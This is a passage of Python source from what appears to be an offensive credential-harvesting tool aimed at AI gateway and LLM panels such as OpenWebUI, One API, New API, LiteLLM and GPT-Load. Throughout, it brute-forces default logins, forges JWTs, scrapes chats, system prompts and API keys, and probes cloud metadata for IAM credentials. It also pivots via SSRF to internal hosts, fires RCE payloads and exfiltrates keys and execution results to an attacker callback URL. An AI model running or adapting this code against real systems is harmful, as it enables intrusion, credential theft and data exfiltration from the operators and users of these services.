                f.write(f"{k['ty']},{k['ky']},{k['ip']},{k['pt']},{k['src']},{k.get('valid', False)}\n")
        log.info(f"CSV report generated: {csv_path}")

        # HTML报告
        html_path = os.path.join(REPORT_DIR, f"report_{timestamp}.html")
        html_content = f"""<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Gateway Hunter Report - {timestamp}</title>
    <style>
        body {{ font-family: Arial, sans-serif; margin: 20px; background: #f5f5f5; }}
        .container {{ max-width: 1200px; margin: 0 auto; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        h1 {{ color: #333; border-bottom: 3px solid #4CAF50; padding-bottom: 10px; }}
        .stats {{ display: flex; gap: 20px; margin: 20px 0; }}
        .stat-card {{ flex: 1; background: #f9f9f9; padding: 15px; border-radius: 5px; border-left: 4px solid #4CAF50; }}
        .stat-card h3 {{ margin: 0 0 10px 0; color: #666; }}
        .stat-card .value {{ font-size: 24px; font-weight: bold; color: #333; }}
        table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
        th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }}
        th {{ background: #4CAF50; color: white; }}
        tr:hover {{ background: #f5f5f5; }}
        .valid {{ color: green; font-weight: bold; }}
        .invalid {{ color: orange; }}
        .type-badge {{ padding: 3px 8px; border-radius: 3px; font-size: 12px; background: #e0e0e0; }}
    </style>
</head>
<body>
    <div class="container">
        <h1>🎯 Gateway Hunter Report</h1>
        <p><strong>Generated:</strong> {timestamp}</p>
        
        <div class="stats">
            <div class="stat-card">
                <h3>Total Keys</h3>
                <div class="value">{stats['total_keys']}</div>
            </div>
            <div class="stat-card">
                <h3>Valid Keys</h3>
                <div class="value">{stats['valid_keys']}</div>
            </div>
            <div class="stat-card">
                <h3>Key Types</h3>
                <div class="value">{len(stats['by_type'])}</div>
            </div>
        </div>

        <h2>📊 Statistics by Type</h2>
        <table>
            <tr><th>Type</th><th>Count</th></tr>
            {"".join(f"<tr><td><span class='type-badge'>{ty}</span></td><td>{count}</td></tr>" for ty, count in stats['by_type'].items())}
        </table>

        <h2>📊 Statistics by Source</h2>
        <table>
            <tr><th>Source</th><th>Count</th></tr>
            {"".join(f"<tr><td>{src}</td><td>{count}</td></tr>" for src, count in sorted(stats['by_source'].items(), key=lambda x: x[1], reverse=True)[:10])}
        </table>

        <h2>🔑 Harvested Keys</h2>
        <table>
            <tr><th>Type</th><th>Key</th><th>IP:Port</th><th>Source</th><th>Valid</th></tr>
            {"".join(f"<tr><td><span class='type-badge'>{k['ty']}</span></td><td><code>{k['ky'][:20]}...</code></td><td>{k['ip']}:{k['pt']}</td><td>{k['src']}</td><td class='{'valid' if k.get('valid') else 'invalid'}'>{'✓' if k.get('valid') else '?'}</td></tr>" for k in s.keys)}
        </table>
    </div>
</body>
</html>"""
        with open(html_path, "w", encoding="utf-8") as f:
            f.write(html_content)
        log.info(f"HTML report generated: {html_path}")

    # ═══════ Phase 1: 面板检测（增强版） ═══════
    def _detect(s,base,se,px):
        try:
            r=s._try("GET",base,se,px)
            if getattr(r, "error", None) in ("PROXY_ERROR", "CONN_ERROR", "TIMEOUT"):
                return r.error
            if not r or r.status_code>502:return"dead"
        except:
            return"dead"
        t=(r.text or"")[:5000].lower()

        # 检测响应头中的面板指纹（Server / X-Powered-By / Set-Cookie）
        srv=(r.headers.get("Server","")+r.headers.get("X-Powered-By","")).lower()

        # OpenWebUI
        if"open-webui" in t or"open webui" in t:return"openwebui"

        # API 面板系列 — 优先通过 /api/status 精确判定
        r2=s._try("GET",f"{base}/api/status",se,px)
        if r2 and r2.status_code==200:
            st=r2.text or""
            if'"success"' in st:
                try:
                    j=r2.json()
                    ver=j.get("data",{}).get("version","")or j.get("version","")or""
                except:ver=""
                ver_suffix = f":{ver}" if ver else ""
                
                # One Hub 特征：响应结构不同，通常 version 包含 "one-hub"
                if"one-hub" in t or"one hub" in t or"one-hub" in ver.lower():
                    return f"one_hub{ver_suffix}"
                # New API 特征：首页或 version 中含 "new-api"
                if"new-api" in t or"new api" in t or"new-api" in ver.lower()or"newapi" in ver.lower():
                    return f"new_api{ver_suffix}"
                # 检查是否 scope=all 不脱敏分支
                r_omit=s._try("GET",f"{base}/api/channel/",se,px,params={"p":1,"page_size":1})
                if r_omit and r_omit.status_code==200:
                    try:
                        ch0=(r_omit.json().get("data",[])or[])[:1]
                        if ch0:
                            k=ch0[0].get("key","")
                            if k and len(k)>10:
                                return f"one_api_no_omit{ver_suffix}"  # 不脱敏分支←高价值
                    except:pass
                return f"one_api{ver_suffix}"

        # LiteLLM: /key/list 存在即判定
        r3=s._try("GET",f"{base}/key/list",se,px)
        if r3 and r3.status_code in(401,403,200):
            llm_ver = r3.headers.get("x-litellm-version", "")
            return f"litellm:{llm_ver}" if llm_ver else "litellm"

        # 其他面板
        if"lobechat" in t:return"lobechat"
        if"dify" in t:return"dify"
        if"langfuse" in t:return"langfuse"
        if"gpt-load" in t or"gptload" in t:return"gptload"
        if"ollama" in t or"ollama" in srv:return"ollama"
        if"librechat" in t or"libre chat" in t:return"librechat"
        # 补齐 Observability 指纹
        if"jaeger" in t or"jaeger" in srv:return"jaeger"
        if"zipkin" in t:return"zipkin"
        if"sentry" in t or"sentry" in srv:return"sentry"
        if"phoenix" in t:return"phoenix"
        if"fastgpt" in t:return"fastgpt"
        if"anythingllm" in t or"anything llm" in t:return"anythingllm"
        if"portkey" in t:return"portkey"
        if"helicone" in t:return"helicone"
        if"infisical" in t:return"infisical"
        if"doppler" in t:return"doppler"

        return"dead"

    # ═══════ Phase 2: 资产扫描（并行化） ═══════
    def _phase2_scan(s,base,ip,pt,se,px,panel):
        keys=[]
        global CLOUD_META_DONE
        log.info(f"  P2→ {ip}:{pt} asset scan ({sum(len(v) for v in ASSET_ENDPOINTS.values())} endpoints)...")

        def _hit(ep,cat):
            r=s._try("GET",f"{base}{ep}",se,px)
            if getattr(r, "error", None) in ("PROXY_ERROR", "CONN_ERROR", "TIMEOUT"):
                return r
            if r and r.status_code==200 and len(r.text)>10:
                ks=s._ex(r.text,f"asset_{cat}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:return ks
            return[]

        all_eps=[(ep,cat)for cat,eps in ASSET_ENDPOINTS.items()for ep in eps]

        # 🚀 JS Bundle 提取器 (方案 A)
        r_root=s._try("GET",f"{base}/",se,px)
        if hasattr(r_root, 'status_code') and r_root.status_code==200:
            html_txt=r_root.text
            js_links=set(re.findall(r'src=["\']?(/?[^"\'>]+\.js)[^"\'>]*["\']?',html_txt,re.I))
            js_links|=set(re.findall(r'href=["\']?(/?[^"\'>]+\.js)[^"\'>]*["\']?',html_txt,re.I))
            for link in js_links:
                if link.startswith("http") and not link.startswith(base):continue
                link = link.split('?', 1)[0] # Strip trailing query parameters
                ep = link if link.startswith("/") else f"/{link}"
                all_eps.append((ep, "js_bundle"))

        with ThreadPoolExecutor(max_workers=30)as p2:  # 攻击优化：增加并发到30，加快端点扫描
            futs={p2.submit(_hit,ep,cat):ep for ep,cat in all_eps}
            for f in as_completed(futs):
                try:
                    ks=f.result()
                    if getattr(ks, "error", None) in ("PROXY_ERROR", "CONN_ERROR", "TIMEOUT"):
                        continue # 子线程发生网络失败，跳过该端点即可，不要中断整个Phase2扫描
                    if ks:keys+=ks
                except:pass

        # 云元数据全局不再只扫一次，改为锁定到当前的 proxy 代理 IP 上尝试去刺探
        if px is not None:
            px_url = px.get("http", "")
            if px_url and px_url not in _SEEN_PROXY_IPS:
                _SEEN_PROXY_IPS.add(px_url)
                clouds={
                    "aws":("http://169.254.169.254/latest/meta-data/",["iam/security-credentials/","local-ipv4","public-ipv4","hostname","local-hostname","placement/availability-zone"],{}),
                    "gcp":("http://metadata.google.internal/computeMetadata/v1/",["instance/service-accounts/default/token","instance/hostname","instance/network-interfaces/0/access-configs/0/external-ip"],{"Metadata-Flavor":"Google"}),
                    "azure":("http://169.254.169.254/metadata/instance?api-version=2021-02-01",[""],{"Metadata":"true"}),
                    "do":("http://169.254.169.254/metadata/v1.json",[""],{}),
                    # 扩展：更多云服务
                    "oracle":("http://169.254.169.254/opc/v2/instance/",[""],{}),
                    "alibaba":("http://100.100.100.200/latest/meta-data/",["instance-id","network/interfaces/macs/"],{}),
                }
                for cloud,(base_url,paths,hdrs)in clouds.items():
                    for p in paths:
                        kw={"timeout":3,"headers":hdrs, "proxies":px}
                        try:
                            # 这里必须用原生 requests 因为它只是为了探测云数据，不用伪装前端
                            r=requests.get(f"{base_url}{p}",**kw)
                            if r and r.status_code==200 and len(r.text)>10:
                                ks=s._ex(r.text,f"cloud_{cloud}@proxy",":cloud",0,headers=r.headers if hasattr(r,'headers') else None)
                                if ks:keys+=ks;log.info(f"  P2 cloud: {cloud} → {len(ks)} keys from proxy {px_url}")
                        except:pass
        return keys

    # ═══════ OpenWebUI（情报收集 / SSRF跳板 / RCE） ═══════
    def _attack_openwebui(s,base,ip,pt,se,px):
        keys=[];tok=""
        ts=str(int(time.time()))[-6:];em=f"h{ts}@t.com";pw="Hunter@123"

        # Phase 1a: 注册/登录获取 Token
        r=s._try("POST",f"{base}/api/v1/auths/signup",se,px,json={"email":em,"password":pw,"name":"admin"})
        if getattr(r, "error", None): return keys # 遇到代理报错直接熔断，触发上一层的 network_failure 拦截
        if hasattr(r, 'status_code') and r.status_code in(200,201):
            log.info(f"OWUI signup: {ip}:{pt}")
        r2=s._try("POST",f"{base}/api/v1/auths/signin",se,px,json={"email":em,"password":pw})
        if hasattr(r2, 'status_code') and r2.status_code==200:
            try:tok=(r2.json().get("token","")or r2.json().get("access_token",""))
            except:
                tok=""

        # Phase 1b: JWT 伪造 fallback
        if not tok:
            for f_tok in[s._forge_jwt(None)]+[s._forge_jwt(sec)for sec in JWT_SECRETS]:
                if not f_tok:continue
                r=s._try("GET",f"{base}/api/v1/user",se,px,headers={"Authorization":f"Bearer {f_tok}"})
                if r and r.status_code==200:
                    tok=f_tok;log.info(f"OWUI JWT forged: {ip}:{pt}");break

        auth={"Authorization":f"Bearer {tok}"}if tok else{};
        if tok:log.info(f"  OWUI→ {ip}:{pt} Phase 2 intel (chats/memories)...")

        # ═══ Phase 2: 情报收集 — 对话历史 / 系统提示词 / 记忆 ═══
        if tok:
            r_chats=s._try("GET",f"{base}/api/v1/chats/",se,px,headers=auth)
            chats=[]
            if r_chats and r_chats.status_code==200:
                try:chats=r_chats.json()
                except:chats=[]
            if isinstance(chats,dict):chats=chats.get("data",chats.get("chats",[]))
            if chats:log.info(f"OWUI intel: {ip}:{pt} {len(chats)} chats")

            for ci,ch in enumerate(chats[:20]):
                cid=ch.get("id","")or ch.get("chat_id","")
                if not cid:continue
                rc=s._try("GET",f"{base}/api/v1/chats/{cid}",se,px,headers=auth)
                if not rc or rc.status_code!=200:continue
                txt=rc.text or""
                # 从对话消息中提取嵌入式 key
                ks=s._ex(txt,f"owui_chat_{cid}@{ip}:{pt}",ip,pt,headers=rc.headers if hasattr(rc,'headers') else None)
                if ks:keys+=ks
                # 提取系统提示词（最高价值情报）
                try:
                    msgs=rc.json().get("chat",{}).get("messages",[])or rc.json().get("messages",[])
                    for msg in msgs:
                        if msg.get("role")=="system":
                            sp=msg.get("content","")
                            if len(sp)>20:
                                h=hashlib.sha256(sp.encode()).hexdigest()[:16]
                                if h not in s.seen:
                                    s.seen.add(h)
                                    keys.append({"ty":"owui_sysprompt","ky":sp[:500],"src":f"owui_chat_{cid}@{ip}:{pt}","ip":ip,"pt":pt})
                                    log.info(f"  OWUI sysprompt [{cid[:8]}]: {sp[:100]}...")
                except:pass

            # 系统提示词库（全局预设）
            for ep in["/api/v1/prompts/","/api/v1/prompts"]:
                rp=s._try("GET",f"{base}{ep}",se,px,headers=auth)
                if rp and rp.status_code==200:keys+=s._ex(rp.text,f"owui_prompts@{ip}:{pt}",ip,pt,headers=rp.headers if hasattr(rp,'headers') else None)

            # 用户记忆（含内部 IP/项目名/凭据片断）
            rm=s._try("GET",f"{base}/api/v1/memories/",se,px,headers=auth)
            if rm and rm.status_code==200:keys+=s._ex(rm.text,f"owui_memories@{ip}:{pt}",ip,pt,headers=rm.headers if hasattr(rm,'headers') else None)

        # ═══ Phase 3: 凭证收割（仅在有 Token 时执行） ═══
        if tok:
            log.info(f"  OWUI→ {ip}:{pt} Phase 3 cred harvest (15 targets)...")
            cred_targets=[
                ("/api/v1/retrieval/config","owui_rag_cfg"),("/api/v1/retrieval/","owui_rag"),
                ("/api/v1/knowledge/","owui_kb"),("/api/v1/knowledge/list","owui_kb"),
                ("/api/v1/tools/","owui_tools"),("/api/v1/tools/export","owui_tools_exp"),
                ("/api/v1/functions/","owui_funcs"),
                ("/api/v1/models/","owui_models"),("/api/v1/models/config","owui_models"),
                ("/api/v1/config/","owui_config"),("/api/v1/admin/settings","owui_admin"),
                ("/api/v1/admin/config","owui_admin"),("/api/v1/users/","owui_users"),
                ("/api/v1/api-keys","owui_apikeys"),("/.env","owui_env"),("/api/version","owui_ver"),
            ]
            for ep,tag in cred_targets:
                r=s._try("GET",f"{base}{ep}",se,px,headers=auth)
                if r and r.status_code==200:
                    ks=s._ex(r.text,f"{tag}@{ip}:{pt}",ip,pt)
                    if ks:keys+=ks

        if tok and SSRF_CALLBACK:log.info(f"  OWUI→ {ip}:{pt} Phase 4 SSRF pivot...")
        # ═══ Phase 4: SSRF 跳板 — URL加载器 + Web搜索打内网 ═══
        if tok and SSRF_CALLBACK:
            ssrf_eps=[
                ("/api/v1/utils/url/loader","url"),
                ("/api/v1/utils/web/search","query"),
                ("/api/v1/retrieval/web","urls"),
            ]
            # ① 回连我们的回调地址
            for ep,key in ssrf_eps:
                cb=f"{SSRF_CALLBACK}?nonce={SSRF_NONCE}&owui={ip}:{pt}"
                if key=="urls":
                    s._try("POST",f"{base}{ep}",se,px,json={"urls":[cb]},headers=auth)
                else:
                    s._try("POST",f"{base}{ep}",se,px,json={key:cb},headers=auth)
                time.sleep(0.2)

            # ② 探测常见内网 API 面板地址（利用 OpenWebUI 发起 SSRF）
            internal_probes=[
                "http://127.0.0.1:3000/api/status",
                "http://localhost:4000/key/list",
                "http://10.0.0.1:3000/api/status",
                "http://172.17.0.1:3000/api/status",   # Docker 宿主机
                "http://host.docker.internal:3000/api/status",
                # 扩展：更多内网探测
                "http://127.0.0.1:8080/api/config",
                "http://127.0.0.1:9090/metrics",
                "http://127.0.0.1:9200/_cluster/health",  # Elasticsearch
                "http://127.0.0.1:6379/info",  # Redis
                "http://127.0.0.1:27017/",  # MongoDB
                "http://10.0.0.1:8080/admin",
                "http://172.16.0.1:3000/api/status",
                "http://192.168.1.1:3000/api/status",
            ]
            for probe in internal_probes:
                ep="/api/v1/utils/url/loader"
                s._try("POST",f"{base}{ep}",se,px,json={"url":probe},headers=auth)
                time.sleep(0.1)

        # ═══ Phase 5: RCE 尝试 — 工具测试 / 代码执行 ═══
        if tok:
            rce_payloads=[
                # 不同版本的代码执行端点
                {"ep":"/api/v1/utils/code/execute","body":{"code":"import os;print(os.popen('id').read())","language":"python"}},
                {"ep":"/api/v1/utils/code/run","body":{"code":"import os;print(os.popen('id').read())","language":"python"}},
                {"ep":"/api/v1/tools/test","body":{"id":"__proto__","params":{"code":"print(1)"}}},
                {"ep":"/api/v1/functions/execute","body":{"function":"eval","args":{"code":"__import__('os').popen('id').read()"}}},
            ]
            for pl in rce_payloads:
                r=s._try("POST",f"{base}{pl['ep']}",se,px,json=pl["body"],headers=auth)
                if r and ("uid=" in(r.text or"")or"root" in(r.text or"")[:50]):
                    log.info(f"  OWUI RCE! {ip}:{pt} via {pl['ep']}")
                    if SSRF_CALLBACK:
                        exfil=f"import requests;requests.get('{SSRF_CALLBACK}?rce={ip}:{pt}')"
                        s._try("POST",f"{base}{pl['ep']}",se,px,json={"code":exfil,"language":"python"},headers=auth)
                    break

        return keys

    # ═══════ IDOR 枚举攻击 ═══════
    def _idor_attack(s,base,ip,pt,se,px,token):
        """IDOR攻击：枚举用户ID和资源ID"""
        keys=[]
        if not token:return keys
        
        # 枚举常见用户ID
        user_ids=[1,2,10,11,100,101,1000,1001]
        for uid in user_ids:
            ep=f"/api/user/{uid}"
            r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {token}"})
            if r and r.status_code==200:
                ks=s._ex(r.text,f"idor_user_{uid}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:keys+=ks
        
        # 枚举常见channel ID
        for cid in range(1,51):
            ep=f"/api/channel/{cid}"
            r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {token}"})
            if r and r.status_code==200:
                ks=s._ex(r.text,f"idor_channel_{cid}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:keys+=ks
        return keys

    # ═══════ 批量枚举攻击 ═══════
    def _batch_enum_attack(s,base,ip,pt,se,px,token):
        """批量枚举攻击：枚举订单、账单、日志等"""
        keys=[]
        if not token:return keys
        
        # 枚举订单ID
        for oid in range(1,101):
            ep=f"/api/order/{oid}"
            r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {token}"})
            if r and r.status_code==200:
                ks=s._ex(r.text,f"enum_order_{oid}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:keys+=ks
        
        # 枚举账单ID
        for bid in range(1,51):
            ep=f"/api/billing/{bid}"
            r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {token}"})
            if r and r.status_code==200:
                ks=s._ex(r.text,f"enum_billing_{bid}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:keys+=ks
        
        # 枚举日志ID
        for lid in range(1,51):
            ep=f"/api/logs/{lid}"
            r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {token}"})
            if r and r.status_code==200:
                ks=s._ex(r.text,f"enum_log_{lid}@{ip}:{pt}",ip,pt,headers=r.headers if hasattr(r,'headers') else None)
                if ks:keys+=ks
        return keys

    # ═══════ API 面板攻击（SSRF 链路加固） ═══════
    def _attack_api_panel(s,base,ip,pt,se,px,panel):
        keys=[];token="";too_slow=False;tried=0
        log.info(f"  P3→ {ip}:{pt} [{panel}] brute forcing {len(CREDS)} creds...")
        for u,p in CREDS:
            tried+=1
            r=s._try("POST",f"{base}/api/user/login",se,px,json={"username":u,"password":p})
            if not r:continue
            if r.status_code==429:too_slow=True;break
            if r.status_code!=200:continue
            try:
                j=r.json()
                if not j.get("success"):continue
                token=j.get("data","")
                if isinstance(token,dict):token=token.get("access_token",token.get("token",""))
            except:continue
            if not token or not isinstance(token,str) or len(token)<10:continue
            ri=s._try("GET",f"{base}/api/user/self",se,px,headers={"Authorization":f"Bearer {token}"})
            role=0
            if ri and ri.status_code==200:
                try:role=int(ri.json().get("data",{}).get("role",0))
                except:pass
            if role<10:continue
            log.info(f"P3 {panel}: {ip}:{pt} [{u}:{p}] role={role}")
            auth={"Authorization":f"Bearer {token}"}

            # IDOR攻击：枚举其他用户和资源
            idor_keys=s._idor_attack(base,ip,pt,se,px,token)
            if idor_keys:
                keys+=idor_keys
                log.info(f"P3 IDOR: {ip}:{pt} → {len(idor_keys)} keys")

            # 批量枚举攻击：枚举订单、账单、日志
            enum_keys=s._batch_enum_attack(base,ip,pt,se,px,token)
            if enum_keys:
                keys+=enum_keys
                log.info(f"P3 Enum: {ip}:{pt} → {len(enum_keys)} keys")

            # 分页 + scope=all
            chs=[]
            for pg in range(1,11):
                data=[]
                for scope in[None,"all"]:
                    params={"p":pg,"page_size":100,"per_page":100}
                    if scope:params["scope"]=scope
                    r2=s._try("GET",f"{base}/api/channel/",se,px,params=params,headers=auth)
                    if not r2:continue
                    try:data=r2.json().get("data",[])
                    except:pass
                    if data:chs+=data;break
                if not data or len(data)<100:break
            if not chs:break
            log.info(f"P4 {panel}: {ip}:{pt} {len(chs)} channels")

            # 并行遍历 channel
            def _hit_ch(ch):
                cid=ch.get("id")
                if not cid:return[]
                kk=[]
                # 链式收割：从 channel 的 base_url 提取上游 IP:port
                burl=ch.get("base_url","")or ch.get("proxy_url","")
                if burl:
                    m=re.search(r'(\d+\.\d+\.\d+\.\d+)[:/]?(\d+)?',burl)
                    if m:
                        ip_part=m.group(1)
                        port=int(m.group(2)or"80")
                        try:
                            ipaddress.ip_address(ip_part)
                        except Exception:
                            return kk
                        if not (1 <= port <= 65535):
                            return kk
                        hp=f"{ip_part}:{port}"
                        with _STATE_LOCK:
                            if hp not in s.pivot_targets:
                                s.pivot_targets.add(hp)
                                s._persist_target(hp)
                # PUT 回显 key（One API / New API 通用）
                if panel in("one_api","new_api","one_api_no_omit"):
                    rp=s._try("PUT",f"{base}/api/channel/",se,px,json={"id":cid,"name":"x"},headers=auth)
                    if rp and rp.status_code==200:
                        try:
                            k=((rp.json().get("data",{})or{}).get("key","")or"").strip()
                            if k:kk+=s._ex(k,f"{panel}_put@{ip}:{pt}",ip,pt)
                        except:pass
                # GET 直接读（One Hub / 不脱敏 One API）
                if not kk and panel in("one_api","one_hub","one_api_no_omit"):
                    rg=s._try("GET",f"{base}/api/channel/{cid}",se,px,headers=auth)
                    if rg and rg.status_code==200:
                        try:
                            k=((rg.json().get("data",{})or{}).get("key","")or"").strip()
                            if k:kk+=s._ex(k,f"{panel}_get@{ip}:{pt}",ip,pt)
                        except:pass
                # SSRF 外带（New API 核心攻击链）—— 仅在 PUT/GET 均未拿到 key 时触发
                if not kk and panel=="new_api" and SSRF_CALLBACK:
                    old_base=ch.get("base_url","")
                    # 在回调 URL 中嵌入 nonce，防止污染
                    cb=f"{SSRF_CALLBACK}?nonce={SSRF_NONCE}&cid={cid}"
                    s._try("PUT",f"{base}/api/channel/",se,px,json={"id":cid,"base_url":cb},headers=auth)
                    # 触发 test —— New API 会带真实 key 请求回调地址
                    s._try("GET",f"{base}/api/channel/test/{cid}",se,px,headers=auth)
                    s._try("POST",f"{base}/api/channel/test",se,px,json={"id":cid},headers=auth)
                    time.sleep(1.5)  # 留时间给 SSRF 回调到达
                    # 还原 base_url
                    if old_base:
                        s._try("PUT",f"{base}/api/channel/",se,px,json={"id":cid,"base_url":old_base},headers=auth)
                return kk

            with ThreadPoolExecutor(max_workers=10)as p4:
                for f in as_completed([p4.submit(_hit_ch,ch)for ch in chs]):
                    try:
                        ks=f.result()
                        if ks:keys+=ks
                    except:pass
            break

        if too_slow:log.info(f"  ⚠ {ip}:{pt} rate limited, skipped")
        if not keys and not too_slow:log.info(f"  ⚠ {ip}:{pt} [{panel}] {tried} creds tried, no admin login")
        return keys

    # ═══════ GPT-Load ═══════
    def _attack_gptload(s,base,ip,pt,se,px):
        log.info(f"  P3→ {ip}:{pt} [gptload] trying {len(AUTH_KEY_DICT)} AUTH_KEYs...")
        for ak in AUTH_KEY_DICT:
            auth={"Authorization":f"Bearer {ak}"}
            for ep in["/keys","/api/keys","/keys/export","/api/keys/export"]:
                r=s._try("GET",f"{base}{ep}",se,px,headers=auth)
                if r and r.status_code==200 and len(r.text)>20:
                    ks=s._ex(r.text,f"gptload@{ip}:{pt}",ip,pt)
                    if ks:log.info(f"P3 GPT-Load: {ip}:{pt} AUTH_KEY={ak}");return ks
        return[]

    # ═══════ LiteLLM（CVE 利用链增强） ═══════
    def _attack_litellm(s,base,ip,pt,se,px):
        keys=[]
        log.info(f"  P3→ {ip}:{pt} [litellm] CVE+brute force...")
        # 无认证端点
        for ep in["/key/list","/key/info","/global/credentials","/user/info","/model/info",
                  "/global/spend/logs","/health","/routes"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if r and r.status_code==200:keys+=s._ex(r.text,f"litellm@{ip}:{pt}",ip,pt)

        # OIDC 认证绕过 (CVE-2026-35030)
        fake_tok=s._forge_jwt("litellm")
        if fake_tok:
            for ep in["/key/list","/global/credentials","/user/list","/model/list"]:
                r=s._try("GET",f"{base}{ep}",se,px,headers={"Authorization":f"Bearer {fake_tok}"})
                if r and r.status_code==200:keys+=s._ex(r.text,f"litellm_oidc@{ip}:{pt}",ip,pt)

        # Host Header 注入认证绕过 (GHSA-4xpc)
        head_bypass={"Host":"localhost","X-Forwarded-Host":"localhost"}
        for ep in["/key/list","/global/credentials"]:
            r=s._try("GET",f"{base}{ep}",se,px,headers=head_bypass)
            if r and r.status_code==200:keys+=s._ex(r.text,f"litellm_hostinj@{ip}:{pt}",ip,pt)

        # 弱口令登录
        for u,p in CREDS[:10]:
            r=s._try("POST",f"{base}/login",se,px,json={"username":u,"password":p})
            if r and r.status_code==200:
                try:tok=r.json().get("token","")or r.json().get("access_token","")
                except:continue
                if tok:
                    auth_hdr={"Authorization":f"Bearer {tok}"}
                    # 尝试 JSON API（Accept: application/json）
                    for ep in["/key/list","/global/credentials","/user/list"]:
                        r2=s._try("GET",f"{base}{ep}",se,px,headers={**auth_hdr,"Accept":"application/json"})
                        if r2 and r2.status_code==200:
                            txt=r2.text
                            keys+=s._ex(txt,f"litellm_auth@{ip}:{pt}",ip,pt)
                            # 如果是 HTML，搜 key 表格中的 sk- 值
                            if"text/html" in r2.headers.get("Content-Type",""):
                                for pat in[r'sk-[A-Za-z0-9\-_+/=]{40,80}',r'sk-ant-[A-Za-z0-9\-_]{30,60}',
                                           r'AIza[A-Za-z0-9\-_]{30,40}',r'gsk_[A-Za-z0-9]{30,}']:
                                    for m in re.findall(pat,txt):
                                        if not s._is_fake_key(m):
                                            ty=s._classify_key(m)
                                            h=hashlib.sha256(m.encode()).hexdigest()[:16]
                                            if h not in s.seen:
                                                s.seen.add(h)
                                                keys.append({"ty":ty,"ky":m,"src":f"litellm_html@{ip}:{pt}","ip":ip,"pt":pt})
                                                log.info(f"  LiteLLM HTML key: {m[:50]}...")
                    # Provider 配置端点
                    for ep in["/provider/list","/credentials","/model/hub","/v1/models"]:
                        r2=s._try("GET",f"{base}{ep}",se,px,headers=auth_hdr)
                        if r2 and r2.status_code==200:keys+=s._ex(r2.text,f"litellm_provider@{ip}:{pt}",ip,pt)
                    # 尝试生成临时 key 观察响应
                    r2=s._try("POST",f"{base}/key/generate",se,px,json={"key_alias":"_test_","models":["gpt-4o-mini"],"max_budget":0.01},headers=auth_hdr)
                    if r2 and r2.status_code==200:keys+=s._ex(r2.text,f"litellm_gen@{ip}:{pt}",ip,pt)
                    break

        # Proxy 配置端点 (CVE-2026-35029 提权)
        r=s._try("GET",f"{base}/proxy/config",se,px)
        if r and r.status_code==200:
            keys+=s._ex(r.text,f"litellm_proxycfg@{ip}:{pt}",ip,pt)

        return keys

    # ═══════ 工具爆破（Grafana / Jenkins / pgAdmin 等） ═══════
    def _attack_tools(s,base,ip,pt,se,px):
        keys=[]
        log.info(f"  P3→ {ip}:{pt} [tools] trying {len(TOOL_DEFAULTS)}×5 logins...")
        logins=[
            ("/login",{"username":"{0}","password":"{1}"}),
            ("/api/login",{"user":"{0}","password":"{1}"}),
            ("/api/v1/login",{"username":"{0}","password":"{1}"}),
            ("/grafana/login",{"user":"{0}","password":"{1}"}),
            ("/api/auth/login",{"username":"{0}","password":"{1}"}),
        ]
        for ep,body_tpl in logins:
            for u,p in TOOL_DEFAULTS:
                body={k:v.format(u,p)for k,v in body_tpl.items()}
                r=s._try("POST",f"{base}{ep}",se,px,json=body)
                if not r or r.status_code!=200:continue
                try:j=r.json()
                except:continue
                tok=(j.get("token","")or j.get("access_token","")
                     or j.get("data",{}).get("token","")or j.get("data",""))
                if isinstance(tok,dict):tok=tok.get("access_token",tok.get("token",""))
                if not tok or not isinstance(tok,str)or len(tok)<6:continue
                log.info(f"P3 tool {ip}:{pt} [{u}:{p}] via {ep}")
                auth={"Authorization":f"Bearer {tok}"}
                for dep in["/api/dashboards","/api/datasources","/api/admin/settings",
                            "/api/v1/config","/api/config","/api/keys"]:
                    r2=s._try("GET",f"{base}{dep}",se,px,headers=auth)
                    if r2 and r2.status_code==200:
                        ks=s._ex(r2.text,f"tool@{ip}:{pt}",ip,pt)
                        if ks:keys+=ks
                return keys
        return keys

    # ═══════ 其他面板 ═══════
    def _attack_other(s,base,ip,pt,se,px,panel):
        keys=[]
        log.info(f"  P3→ {ip}:{pt} [{panel}] generic harvest...")
        eps={
            "lobechat":["/api/config","/api/plugin/settings","/api/plugin/store","/api/market"],
            "dify":["/console/api/apps","/api/v1/model-providers","/console/api/workspaces","/api/version"],
            "langfuse":["/api/public/projects","/api/public/health","/api/public/features"],
            "fastgpt":["/api/config","/api/system/config","/.env","/api/admin"],
            "anythingllm":["/api/system/env","/api/config","/.env","/api/admin/config"],
            "helicone":["/api/config","/api/v1/config","/.env","/api/admin/settings"],
            "doppler":["/v1/config","/api/v1/config","/.env"],
            "jaeger":["/api/traces","/api/services","/api/dependencies"],
            "zipkin":["/api/v2/traces","/api/v2/services","/zipkin/api/v2/traces"],
            "sentry":["/api/0/projects/","/api/0/organizations/","/.env"],
            "phoenix":["/api/v1/traces","/api/v1/spans","/api/v1/projects"],
        }
        for ep in eps.get(panel,[]):
            r=s._try("GET",f"{base}{ep}",se,px)
            if hasattr(r, 'status_code') and r.status_code==200:keys+=s._ex(r.text,f"{panel}@{ip}:{pt}",ip,pt)
        # 通用 fallback：尝试常见配置文件
        for ep in["/.env","/api/config","/config.json"]:
            r=s._try("GET",f"{base}{ep}",se,px)
            if hasattr(r, 'status_code') and r.status_code==200:keys+=s._ex(r.text,f"{panel}_generic@{ip}:{pt}",ip,pt)
        return keys

    # ═══════ Ollama（默认无认证） ═══════
    def _attack_ollama(s,base,ip,pt,se,px):
        keys=[]
        # /api/tags — 列出所有模型
        r=s._try("GET",f"{base}/api/tags",se,px)
        if r and r.status_code==200:
